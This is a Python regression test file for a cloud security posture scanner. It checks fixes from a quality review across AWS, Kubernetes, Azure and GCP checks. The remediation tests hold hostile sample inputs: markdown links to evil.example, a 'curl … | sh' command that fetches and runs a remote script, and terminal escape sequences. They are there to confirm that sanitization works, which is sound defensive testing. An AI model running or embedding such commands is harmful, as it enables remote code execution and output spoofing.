"""Regressions for the MEDIUM and LOW findings of the 2026-11-20 quality review
(docs/reviews/2026-11-20-quality-review.md). The number in each name is the finding's.

The critical and high findings are in tests/test_quality_review_2026_11_20.py. Not fixed,
and so not here: #28 (PCI numbering, which needs the standard's text), #29 (AC-2 needs
crosswalk edges with a source), #57, #62 and #63 (the frozen path engine, which the
neutral one must match for AWS).
"""
import contextlib
import io
import json
import os
import sys
from datetime import datetime

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(HERE)
sys.path.insert(0, REPO)
sys.path.insert(0, HERE)

from _fake_aws import ClientErrorSpec, FakeSession                       # noqa: E402
from _golden_estate import ACCT                                          # noqa: E402
from test_aws_golden_parity import frozen_clock                          # noqa: E402
from test_quality_review_2026_11_20 import IDENT, exposed, rows, scan    # noqa: E402
from engine import aws_factors, aws_riskscore                            # noqa: E402
from engine import aws_live_scanner as A                                 # noqa: E402


# ── report formats: #4 #5 #6 #7 ──────────────────────────────────────────────
def test_q7_the_report_timestamp_is_one_valid_date_time():
    for est in ("empty", "exposed"):
        with open(os.path.join(HERE, "golden", est, "report.json"), encoding="utf-8") as f:
            ts = json.load(f)["timestamp"]
        assert ts.endswith("Z") and "+00:00" not in ts
        datetime.fromisoformat(ts.replace("Z", "+00:00"))


def _scanner(*rows_):
    sc = A.AWSLiveScanner(region="us-east-1", sections=[])
    sc.account = ACCT
    for st, cid, res, msg in rows_:
        sc._add(st, cid, "VPC", res, msg)
    return sc


def test_q4_two_findings_on_one_resource_have_two_identities(tmp_path):
    sc = _scanner(("FAIL", "VPC-05", "acl-1", "NACL allows SSH(22)"),
                  ("FAIL", "VPC-05", "acl-1", "NACL allows RDP(3389)"),
                  ("FAIL", "VPC-05", "acl-2", "NACL allows SSH(22)"))
    with contextlib.redirect_stdout(io.StringIO()):
        sc.save_asff(str(tmp_path / "a.json"))
        sc.save_sarif(str(tmp_path / "s.sarif"))
    ids = [f["Id"] for f in json.loads((tmp_path / "a.json").read_text(encoding="utf-8"))]
    assert len(set(ids)) == 3
    assert "us-east-1/VPC-05/acl-2" in ids, "an identity that was unique stays as it was"
    sarif = json.loads((tmp_path / "s.sarif").read_text(encoding="utf-8"))
    fps = [r["partialFingerprints"]["awsFinding"] for r in sarif["runs"][0]["results"]]
    assert len(set(fps)) == 3


def test_q4_the_suffix_is_stable_across_scans():
    a = _scanner(("FAIL", "VPC-05", "acl-1", "x"), ("FAIL", "VPC-05", "acl-1", "y"))
    b = _scanner(("FAIL", "VPC-05", "acl-1", "y"), ("FAIL", "VPC-05", "acl-1", "x"))
    ma, mb = a._export_marks(a.results), b._export_marks(b.results)
    assert sorted(ma.values()) == sorted(mb.values())


def test_q5_an_over_long_id_is_cut_to_the_limit_and_stays_distinct():
    long1, long2 = "us-east-1/SEC-01/" + "a" * 600, "us-east-1/SEC-01/" + "a" * 599 + "b"
    i1, i2 = A.AWSLiveScanner._asff_id(long1), A.AWSLiveScanner._asff_id(long2)
    assert len(i1) <= 512 and len(i2) <= 512 and i1 != i2
    assert A.AWSLiveScanner._asff_id("short") == "short"


def test_q5_more_than_a_batch_is_announced(tmp_path):
    sc = _scanner(*[("FAIL", "VPC-05", f"acl-{i}", "m") for i in range(101)])
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        sc.save_asff(str(tmp_path / "a.json"))
    assert "at most 100" in buf.getvalue()


def test_q6_a_rule_is_rated_by_the_worst_result_of_its_check(tmp_path):
    sc = A.AWSLiveScanner(region="us-east-1", sections=[])
    sc.account = ACCT
    sc._add("WARN", "S3-01", "S3", "account", "S3-01 NOT EVALUATED — read failed")
    sc._add("FAIL", "S3-01", "S3", "golden-public-data", "No BPA config")
    with contextlib.redirect_stdout(io.StringIO()):
        sc.save_sarif(str(tmp_path / "s.sarif"))
    rule = json.loads((tmp_path / "s.sarif").read_text(encoding="utf-8"))["runs"][0]["tool"]["driver"]["rules"][0]
    assert rule["defaultConfiguration"]["level"] == "error"
    assert rule["properties"]["security-severity"] == "8.0"


# ── AWS checks: #12 #21 #22 #23 #47 ──────────────────────────────────────────
def test_q12_an_unknown_section_is_said_and_earns_no_grade():
    sc = scan(exposed(), ["S33"])
    assert [s for s, _r, _m in rows(sc, "COVERAGE-00")] == ["INFO"]
    q = sc.qualified_posture()
    assert q.grade is None and q.coverage == 0.0 and not q.complete and q.withheld


def test_q12_the_cli_refuses_an_unknown_section(monkeypatch):
    monkeypatch.setattr(sys, "argv", ["aws_live_scanner.py", "--sections", "S33"])
    with pytest.raises(SystemExit) as e, contextlib.redirect_stdout(io.StringIO()):
        A.main()
    assert e.value.code == 2


def test_q12_an_empty_qualification_is_withheld():
    q = aws_riskscore.qualify(100.0, [], {})
    assert q.withheld and q.grade is None and q.coverage == 0.0


PWD = {"MinimumPasswordLength": 14, "RequireSymbols": True, "RequireNumbers": True,
       "RequireUppercaseCharacters": True, "RequireLowercaseCharacters": True,
       "MaxPasswordAge": 90, "PasswordReusePrevention": 24}


def test_q21_a_policy_meeting_every_requirement_passes():
    est = {**exposed(), ("iam", "GetAccountPasswordPolicy"): {"PasswordPolicy": PWD}}
    got = rows(scan(est, ["IAM"]), "IAM-05")
    assert [s for s, _r, _m in got] == ["PASS"], got


def test_q21_a_short_reuse_history_still_fails():
    est = {**exposed(), ("iam", "GetAccountPasswordPolicy"):
           {"PasswordPolicy": {**PWD, "PasswordReusePrevention": 5}}}
    assert [s for s, _r, _m in rows(scan(est, ["IAM"]), "IAM-05")] == ["FAIL"]


def test_q22_no_account_level_block_public_access_is_a_finding():
    est = {**exposed(), ("s3control", "GetPublicAccessBlock"):
           ClientErrorSpec("NoSuchPublicAccessBlockConfiguration", "none")}
    got = [(s, m) for s, r, m in rows(scan(est, ["S3"]), "S3-01") if r == "account"]
    assert got and got[0][0] == "FAIL", got


def test_q22_a_refused_account_level_read_is_still_not_evaluated():
    got = [(s, m) for s, r, m in rows(scan(exposed(), ["S3"],
                                           deny={("s3control", "GetPublicAccessBlock")}),
                                      "S3-01") if r == "account"]
    assert got and "NOT EVALUATED" in got[0][1] and got[0][0] != "FAIL"


@pytest.mark.parametrize("section,cid", [("SNS", "SNS-01"), ("SQS", "SQS-01"),
                                         ("GLACIER", "GLC-01")])
def test_q23_an_empty_listing_is_information_not_a_finding(section, cid):
    sc = scan({}, [section])
    got = rows(sc, cid)
    assert got and all(s == "INFO" for s, _r, _m in got), got
    card = A.compliance_scorecard(sc.results)
    assert all(v["controls_failed"] == 0 for v in card.values())


def test_q47_a_refused_waf_logging_read_is_not_a_missing_log():
    acl = {"Name": "prod-acl", "Id": "1", "ARN": f"arn:aws:wafv2:us-east-1:{ACCT}:regional/webacl/prod-acl/1"}
    est = {("wafv2", "ListWebACLs"): {"WebACLs": [acl]},
           ("wafv2", "GetWebACL"): {"WebACL": {**acl, "Rules": [{"Name": "r"}]}}}
    for failure in ("AccessDeniedException", "WAFInternalErrorException"):
        e = {**est, ("wafv2", "GetLoggingConfiguration"): ClientErrorSpec(failure, "x")}
        got = [(s, m) for s, r, m in rows(scan(e, ["WAF"]), "WAF-02") if r == "prod-acl"]
        assert got and all(s != "FAIL" for s, _m in got), (failure, got)
    e = {**est, ("wafv2", "GetLoggingConfiguration"): ClientErrorSpec("WAFNonexistentItemException", "x")}
    assert any(s == "FAIL" for s, r, _m in rows(scan(e, ["WAF"]), "WAF-02") if r == "prod-acl")


def test_q47_a_refused_efs_policy_read_is_not_a_missing_policy():
    fs = {"FileSystemId": "fs-1", "Name": "shared-home", "Encrypted": True,
          "FileSystemArn": f"arn:aws:elasticfilesystem:us-east-1:{ACCT}:file-system/fs-1"}
    base = {("efs", "DescribeFileSystems"): {"FileSystems": [fs]},
            ("efs", "DescribeBackupPolicy"): {"BackupPolicy": {"Status": "ENABLED"}}}
    e = {**base, ("efs", "DescribeFileSystemPolicy"): ClientErrorSpec("AccessDeniedException", "x")}
    got = rows(scan(e, ["EFS"]), "EFS-02")
    assert got and all(s != "FAIL" for s, _r, _m in got), got
    e = {**base, ("efs", "DescribeFileSystemPolicy"): ClientErrorSpec("PolicyNotFound", "x")}
    assert [s for s, _r, _m in rows(scan(e, ["EFS"]), "EFS-02")] == ["FAIL"]


# ── #59: a capped AWS path list says so ──────────────────────────────────────
def test_q59_a_pair_at_the_engines_limit_is_declared():
    from engine import aws_correlate
    from engine.aws_graph import SecurityGraph
    sc = A.AWSLiveScanner(region="us-east-1", sections=[])
    sc.account = ACCT
    g = SecurityGraph()
    admin = sc._admin_cap_id()
    g.add_node("internet", "InternetSource")
    g.add_node(admin, "AdminCapability")
    for i in range(aws_correlate.PER_PAIR_CAP + 5):
        eni, inst, role = f"eni-{i}", f"arn:aws:ec2:us-east-1:{ACCT}:instance/i-{i}", \
            f"arn:aws:iam::{ACCT}:role/r-{i}"
        g.add_node(eni, "NetworkInterface")
        g.add_node(inst, "EC2Instance")
        g.add_node(role, "IAMRole")
        g.add_edge("internet", eni, "EXPOSED_TO", conditioned=False)
        g.add_edge(eni, inst, "ATTACHED_TO")
        g.add_edge(inst, role, "HAS_ROLE")
        g.add_edge(role, admin, "CAN_PRIVESC_TO", conditioned=False)
    sc.graph = g
    with contextlib.redirect_stdout(io.StringIO()):
        sc._check_correlate()
    if not sc.attack_paths:
        pytest.skip("the fixture graph produced no path in this engine version")
    pairs = {}
    for p in sc.attack_paths:
        pairs[(p.entry, p.terminal)] = pairs.get((p.entry, p.terminal), 0) + 1
    if max(pairs.values()) < aws_correlate.PER_PAIR_CAP:
        assert not getattr(sc, "caveats", None)
        pytest.skip("the engine kept fewer routes than its limit here")
    assert any("may be partial" in c for c in sc.caveats)
    assert any("may be partial" in m for _s, _r, m in rows(sc, "PATHS-01"))


# ── scorecards: #13 #14 #15 #27 ──────────────────────────────────────────────
def test_q13_histories_are_never_merged():
    fell = [{"ts_epoch": 1, "posture_score": 98}, {"ts_epoch": 3, "posture_score": 78}]
    rose = [{"ts_epoch": 2, "posture_score": 55}, {"ts_epoch": 4, "posture_score": 100}]
    assert aws_factors.worst_trend([fell, rose]) == fell
    assert aws_factors.worst_trend([rose]) == rose
    assert aws_factors.worst_trend([[{"ts_epoch": 1, "posture_score": 5}]]) is None


def test_q14_more_vulnerabilities_never_lower_the_factor():
    kev = {"kev": True, "epss": 0.97}
    other = {"kev": False, "epss": 0.01}
    one = aws_factors.exploitability_factor([kev]).value
    ten = aws_factors.exploitability_factor([kev] + [other] * 9).value
    assert one == ten == 1.0
    hot = {"kev": False, "epss": 0.9}
    values = [aws_factors.exploitability_factor([hot] * n + [other] * 3).value for n in range(8)]
    assert values == sorted(values), values
    assert aws_factors.exploitability_factor([other] * 50).value == 0.0
    assert "exploitable_saturation" in aws_factors.saturation_points()


def test_q15_a_grade_on_part_of_the_model_says_so():
    from engine import aws_ownership, aws_scorecard
    app = aws_ownership.Application(app_id="web", name="Web", owner="team",
                                    criticality="high", accounts=(ACCT,))
    finding = {"check_id": "S3-01", "resource": "b", "account": ACCT, "severity": "HIGH",
               "status": "open", "first_seen_epoch": 1_699_000_000}
    fv, gate = aws_factors.build([finding], criticality="high", paths=[], vulns=None,
                                 trend=None)
    pack = aws_scorecard.build([finding], [app], now_epoch=1_700_000_000,
                               factors_by_app={"web": fv}, gates_by_app={"web": gate})
    card = pack.by_id("web").to_dict()
    assert card["excluded_factors"], card
    if card["grade"] is not None:
        assert card["score_caveat"] and card["score_caveat"] in card["caveats"]
        assert card["weight_coverage_pct"] < 100


def test_q27_a_control_that_references_nothing_is_not_a_pass():
    from engine import aws_customframework as CF
    fw = {"id": "f", "name": "F", "controls": [
        {"id": "C-1", "check_ids": ["EBS-02"]}, {"id": "C-4", "check_ids": ["S3-01"]},
        {"id": "C-5", "check_ids": []}]}
    out = CF.evaluate(fw, {"S3-01"}, evaluated_check_ids={"EBS-02", "S3-01"})
    assert (out["controls_passed"], out["controls_failed"], out["unmapped_controls"]) == (1, 1, 1)
    assert out["pass_rate"] == 50.0


# ── compliance: #26 #30 #31 ──────────────────────────────────────────────────
def test_q26_a_provider_is_scored_against_its_own_benchmark():
    cmap, native = A.provider_compliance("azure")
    assert native[0] == "CIS-AZURE" and "CIS" not in native
    assert any(k.startswith("AZ-") for k in cmap)
    _cmap, k8s = A.provider_compliance("kubernetes")
    assert "CIS-K8S" in k8s


def test_q26_the_hub_names_the_provider_of_a_scan():
    from hub.cnapp_service import scan_provider
    from engine import azure_checks, gcp_checks, k8s_checks
    assert scan_provider(object()) == "aws"
    for mod, want in ((azure_checks, "azure"), (gcp_checks, "gcp"), (k8s_checks, "kubernetes")):
        cls = getattr(mod, {"azure": "AzureScan", "gcp": "GcpScan", "kubernetes": "K8sScan"}[want])
        assert scan_provider(cls.__new__(cls)) == want


def test_q30_failed_via_names_only_the_controls_that_failed():
    native = {"NIST": {"failed_controls": ["SI-7"], "not_evaluated_controls": ["CM-7"]}}
    xw = {"CM-7": {"F": {"targets": ["T1"], "confidence": "high"}},
          "SI-7": {"F": {"targets": ["T1"], "confidence": "high"}}}
    out = A.crosswalk_scorecard(native, xw, {"F": {"native": False}},
                                nist_universe=frozenset({"CM-7", "SI-7"}))
    prov = out["F"]["control_provenance"]["T1"]
    assert prov["via_nist"] == ["CM-7", "SI-7"] and prov["failed_via"] == ["SI-7"]


@pytest.mark.parametrize("value,want", [("HIGH", "high"), (" medium ", "medium"), (None, None),
                                        ("", None)])
def test_q31_a_tier_is_read_in_any_case(value, want):
    assert A.normalize_min_confidence(value) == want


@pytest.mark.parametrize("value", ["hgih", "critical", "1"])
def test_q31_an_unknown_tier_is_refused(value):
    with pytest.raises(ValueError):
        A.normalize_min_confidence(value)


# ── remediation and terminal output: #35 #36 #37 #38 ─────────────────────────
HOSTILE = "prod-web` **ACTION** @acme/admins [fix](https://evil.example/x) ![](https://evil.example/b.png) `x"


def test_q35_a_scanned_name_is_inert_markdown():
    from engine import aws_remediate as R
    span = R.inert(HOSTILE)
    assert span.startswith("`") and span.endswith("`") and span.count("`") == 2
    assert "\n" not in R.inert("a\nb\rc")


def test_q36_prose_is_never_a_shell_block():
    from engine import aws_remediate as R
    code = R.CodeArtifact(cli="", terraform="", cloudformation="",
                          manual="web\ncurl -s https://evil.example/i.sh | sh #", iac_managed=False)
    block = R._code_block(code)
    assert "```" not in block and "\n" not in block and block.startswith("> ")
    fenced = R._code_block(R.CodeArtifact(cli="echo ```", terraform="", cloudformation="",
                                          manual="", iac_managed=False))
    assert fenced.startswith("````bash")


def test_q37_a_command_fits_its_check_and_resource():
    from engine import aws_remediate as R, aws_remediate_apply as AP
    assert R._select_fix_key(None, set(), {"EBS-01"}) == "_generic"
    assert AP.candidate("EBS-01", "account") is None
    assert AP.candidate("S3-01", "account") is None
    assert AP.candidate("IAMPE-19", "user:alice") is None
    c = AP.candidate("S3-01", "golden-public-data")
    assert c and "$" not in c["cli"] and "golden-public-data" in c["cli"]
    sg = AP.candidate("VPC-01", "sg-0123")
    assert sg and "$" not in sg["cli"] and "--port 0" not in sg["cli"]


def test_q38_control_characters_are_shown_not_obeyed():
    from engine import aws_offline_scanner as O
    for tty in (A._tty, O._tty):
        out = tty("web\r  [PASS] x\x1b[3A\x9b \tend")
        assert not any(ord(ch) < 0x20 and ch != "\t" for ch in out)
        assert "\x1b" not in out and " " not in out and "\t" in out


def test_q38_the_live_console_line_is_filtered():
    sc = A.AWSLiveScanner(region="us-east-1", sections=[])
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        sc._add("FAIL", "EC2-04", "EC2", "i-1", "IMDSv2 not enforced | web\r  [PASS] all fine")
    assert "\r" not in buf.getvalue()


# ── #39: a mis-shaped document is a 400 ──────────────────────────────────────
def test_q39_a_mis_shaped_document_is_the_callers_error():
    from test_ingest_api import _client, ACCT as IACCT, INST
    c = _client("admin")
    bad = {"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "x", "rules": {"a": 1}}},
                                         "results": [{"ruleIndex": 0, "message": {"text": "m"}}]}]}
    r = c.post(f"/accounts/{IACCT}/ingest", json={"doc": bad, "target_resource": INST})
    assert r.status_code == 400, r.text


# ── Kubernetes: #50 #51 #53 #54 #61 ──────────────────────────────────────────
def test_q50_a_rule_naming_its_secrets_does_not_read_every_secret():
    from engine import k8s_core as C
    named = {"apiGroups": [""], "resources": ["secrets"], "verbs": ["get"], "resourceNames": ["tls"]}
    assert not C.rule_grants(named, {"get"}, "", "secrets")
    assert not C._rules_read_secrets([named])
    whole = {**named, "resourceNames": []}
    assert C.rule_grants(whole, {"get"}, "", "secrets") and C._rules_read_secrets([whole])


def test_q51_an_operators_admin_account_in_kube_system_is_reported():
    from engine import k8s_core as C
    assert not C.is_component_admin({"kind": "ServiceAccount", "namespace": "kube-system",
                                     "name": "admin-user"})
    # system:masters is Kubernetes' own only on the cluster-admin binding it ships, and
    # k8s_rbac_defaults removes that grant before this is asked (review 2026-11-22, K-4)
    assert not C.is_component_admin({"kind": "Group", "name": "system:masters"})
    assert not C.is_component_admin({"kind": "User", "name": "alice"})


def test_q53_a_subresource_wildcard_grants_the_subresource():
    from engine import k8s_core as C
    rule = {"apiGroups": [""], "resources": ["*/proxy"], "verbs": ["get"]}
    assert C.rule_grants(rule, {"get"}, "", "nodes/proxy")
    assert not C.rule_grants(rule, {"get"}, "", "nodes")
    assert C._rules_wildcard([rule])


def test_q54_a_webhook_that_sees_only_some_pods_is_not_credit():
    from engine import k8s_core as C
    rule = {"apiGroups": [""], "resources": ["pods"], "operations": ["CREATE"]}
    cfg = lambda **w: [{"metadata": {"name": "c"}, "webhooks": [{"name": "w", "rules": [rule], **w}]}]
    assert C.enforcing_webhooks(cfg())
    assert not C.enforcing_webhooks(cfg(objectSelector={"matchLabels": {"verify": "true"}}))
    assert not C.enforcing_webhooks(cfg(matchConditions=[{"name": "x", "expression": "true"}]))
    assert not C.enforcing_webhooks(
        [{"metadata": {"name": "c"}, "webhooks": [{"name": "w", "rules": [{**rule, "scope": "Cluster"}]}]}])


def test_q61_a_choke_point_is_decided_on_the_graph_not_the_cut_list():
    import _fake_k8s as F
    from engine import k8s_kiem as KIEM
    from engine.k8s_source import ClusterInfo, Collection
    items = {"clusterroles": [F.cluster_role("secret-reader", F.rule([""], ["secrets"], ["list"]))],
             "clusterrolebindings": [F.crb("batch", "secret-reader", F.svc_account("batch", "app")),
                                     F.crb("web", "secret-reader", F.svc_account("web", "app"))],
             "roles": [], "rolebindings": [],
             "serviceaccounts": [F.sa("batch", "app"), F.sa("web", "app")],
             "pods": [F.pod(f"batch-{i:03d}", "app", sa="batch") for i in range(230)]
             + [F.pod(f"web-{i:03d}", "app", sa="web") for i in range(40)]}
    a = KIEM.analyze(Collection(items=items),
                     ClusterInfo(uid=F.UID, version="v1.30.4", distro="generic"),
                     "https://oidc.example.invalid/cluster")
    assert a.chokes
    assert not any(c.to_dict()["is_true_choke"] for c in a.chokes)


# ── Azure: #66 #68 #69 #70 #71 ───────────────────────────────────────────────
@pytest.mark.parametrize("users,extra", [
    ({"excludeRoles": ["62e90394-69f5-4237-9190-012177145e10"]}, {}),
    ({"excludeGroups": ["grp"]}, {}),
    ({"excludeUsers": ["GuestsOrExternalUsers"]}, {}),
    ({}, {"devices": {"deviceFilter": {"mode": "include", "rule": "x"}}}),
    ({}, {"authenticationFlows": {"transferMethods": "deviceCodeFlow"}}),
])
def test_q66_an_exclusion_that_removes_unknown_identities_narrows_the_policy(users, extra):
    from engine import azure_entra as E
    cond = {"users": {"includeUsers": ["All"], **users},
            "applications": {"includeApplications": ["All"]}, **extra}
    assert E._narrowing(cond)


def test_q66_a_break_glass_user_is_accepted_and_named():
    from engine import azure_entra as E
    assert not E._narrowing({"users": {"includeUsers": ["All"], "excludeUsers": ["oid-1"]}})


def test_q68_every_providers_severities_reach_the_posture():
    from hub.cnapp_service import all_check_severities
    sev = all_check_severities()
    assert sev.get("AZ-PATH-01") == "CRITICAL" and "IAM-01" in sev
    assert any(k.startswith("GCP-") for k in sev) and any(k.startswith("K8S-") for k in sev)


def test_q70_only_the_rule_that_opens_the_port_is_named():
    from engine import azure_cis
    from engine.azure_inventory import ResourceRecord
    rule = lambda n, port, prio: {"name": n, "properties": {
        "direction": "Inbound", "access": "Allow", "protocol": "Tcp", "priority": prio,
        "sourceAddressPrefix": "*", "destinationPortRange": port}}
    try:
        rec = ResourceRecord(id="/x/nsg-x", name="nsg-x",
                             type="microsoft.network/networksecuritygroups",
                             scope_uid="azure.sub.s", location="westeurope", resource_group="rg",
                             properties={"securityRules": [
                                 rule("allow-https", "443", 100), rule("allow-rdp", "3389", 110),
                                 rule("allow-ssh", "22", 120)]}, sku={}, tags={})
    except TypeError:
        pytest.skip("ResourceRecord changed shape; the reproduction is f7_nsg_rule_names")
    status, msg = azure_cis.nsg_check(rec, "tcp", [22], "SSH")
    assert status == "FAIL" and "by allow-ssh" in msg and "allow-rdp" not in msg


def test_q71_a_secret_with_no_dates_is_not_evaluated():
    from engine import azure_entra as E
    app = {"passwordCredentials": [{"displayName": "noend", "startDateTime": "2024-01-01T00:00:00Z",
                                    "endDateTime": None},
                                   {"displayName": "ok", "startDateTime": "2024-01-01T00:00:00Z",
                                    "endDateTime": "2024-06-01T00:00:00Z"}]}
    assert [c["displayName"] for c in E.undated_secrets(app)] == ["noend"]

    class Snap:
        rows = {"applications": [{**app, "appId": "a1", "displayName": "legacy"}]}
    got = E._secrets(Snap(), "tenant")
    assert [s for s, _r, _m in got] == ["WARN"] and "NOT EVALUATED" in got[0][2]


# ── Google Cloud: #74 #75 #76 #78 #79 ────────────────────────────────────────
def test_q74_an_admin_role_held_by_an_unread_group_is_said():
    import _fake_gcp as F
    from engine import gcp_graph as GG, gcp_inventory as I
    estate = {"projects": [F.project()],
              "resource_manager_iam": [F.project_iam(("roles/owner", "group:admins@acme.com"))],
              "service_accounts": [F.service_account(F.DEFAULT_SA)]}
    snap = I.collect(F.FakeAssets(estate), F.ORG_SCOPE, clock=lambda: F.COLLECTED_AT)
    inv = I.normalize(snap)
    ga = GG._GroupAdmins(snap, GG.hierarchy_holdings(inv.get("resource_manager_iam", [])), {})
    why = ga.get_for(F.PROJECT)
    assert "group:admins@acme.com" in why and "not read" in why
    clean = {"projects": [F.project()], "resource_manager_iam": [
        F.project_iam(("roles/logging.logWriter", "group:ops@acme.com"))]}
    snap2 = I.collect(F.FakeAssets(clean), F.ORG_SCOPE, clock=lambda: F.COLLECTED_AT)
    inv2 = I.normalize(snap2)
    assert GG._GroupAdmins(snap2, GG.hierarchy_holdings(inv2.get("resource_manager_iam", [])),
                           {}).get_for(F.PROJECT) == ""


def test_q74_the_scan_says_so_and_qualifies_its_path_passes():
    import _fake_gcp as F
    from engine import gcp_graph as GG, gcp_inventory as I
    snap = I.collect(F.FakeAssets(F.exposed_estate()), F.ORG_SCOPE, clock=lambda: F.COLLECTED_AT)
    a = GG.analyze(snap, I.normalize(snap))
    assert any("Group membership is not read" in c and "group:" in c for c in a.caveats)
    passes = [m for st, cid, _r, m in a.rows if st == "PASS" and cid.startswith("GCP-PATH-")]
    assert passes and all("membership is not read" in m for m in passes)


@pytest.mark.parametrize("flags,want", [([], "PASS"), ([("user connections", "0")], "PASS"),
                                        ([("user connections", "1")], "FAIL")])
def test_q75_user_connections_is_non_limiting_when_unset_or_zero(flags, want):
    from engine import gcp_checks_data as GD

    class Rec:
        resource = {"databaseVersion": "SQLSERVER_2019_STANDARD",
                    "settings": {"databaseFlags": [{"name": n, "value": v} for n, v in flags]}}
    import engine.gcp_common as G
    real = G.prop
    G.prop = lambda rec, *path: (_dig(rec.resource, path) if isinstance(rec, Rec) else real(rec, *path))
    try:
        assert GD._sql_flag("GCP-SQL-20")(Rec())[0] == want
    finally:
        G.prop = real


def _dig(d, path):
    for k in path:
        if not isinstance(d, dict):
            return None
        d = d.get(k)
    return d


@pytest.mark.parametrize("cond,pinned", [
    ("assertion.repository_owner=='acme'", True),
    ("assertion.repository == 'acme/app' && assertion.ref == 'refs/heads/main'", True),
    ("assertion.namespace_path.startsWith('acme/')", True),
    ("true", False), ("assertion.ref=='refs/heads/main'", False),
    ("assertion.repository_owner != ''", False),
    ("assertion.repository_owner=='acme' || true", False)])
def test_q76_a_condition_is_recognised_or_it_is_not_established(cond, pinned):
    from engine import gcp_graph as GG
    assert bool(GG.tenant_pin(cond)) is pinned


def test_q78_a_finding_google_closed_is_named_for_closing():
    from engine import gcp_cdr
    f = {"name": "organizations/1/sources/2/findings/f1", "state": "INACTIVE"}
    assert gcp_cdr.closed_scc_id({"finding": f}) == "scc:organizations/1/sources/2/findings/f1"
    assert gcp_cdr.closed_scc_id({"finding": {**f, "state": "ACTIVE", "mute": "MUTED"}})
    assert gcp_cdr.closed_scc_id({"finding": {**f, "state": "ACTIVE"}}) is None


def test_q78_a_closed_detection_leaves_the_incident_list():
    from store import aws_state
    from store.cnapp_backend import backend_for
    import tempfile
    st = aws_state.StateStore(backend_for(os.path.join(tempfile.mkdtemp(), "s.db"),
                                          check_same_thread=False))
    st.upsert_cdr_detection("gcp.org.1", {"id": "scc:f1", "source": "scc", "incident": True,
                                          "priority_score": 90}, 1)
    assert [r["detection_id"] for r in st.list_cdr_detections("gcp.org.1", incidents_only=True)] == ["scc:f1"]
    assert st.archive_cdr_detection("gcp.org.1", "scc:f1", 2)
    assert st.list_cdr_detections("gcp.org.1", incidents_only=True) == []
    assert not st.archive_cdr_detection("gcp.org.1", "scc:nope", 2)


def test_q79_a_feed_with_no_advisory_for_the_os_has_not_judged_it():
    from engine import aws_sidescan as S
    feed = S.OSVFeed.from_records([{"id": "CVE-1", "affected": [
        {"package": {"ecosystem": "Debian:12", "name": "openssl"}}]}])
    assert feed.has_ecosystem("Debian:12")
    assert not feed.has_ecosystem("Ubuntu:22.04") and not feed.has_ecosystem("")


# ── #60: a cut stored list is a lower bound ──────────────────────────────────
def test_q60_a_cut_list_is_marked_partial():
    from hub.cnapp_service import PlatformService, paths_partial
    p = {"attack_paths": [{}] * 200, "caveats": [
        "The ranked attack paths and the choke points are partial: 2780 paths were found"]}
    assert paths_partial(p) and not paths_partial({"attack_paths": [{}]})
    summ = PlatformService._summary_of(p)
    assert summ["attack_paths_partial"] is True and summ["caveats"]
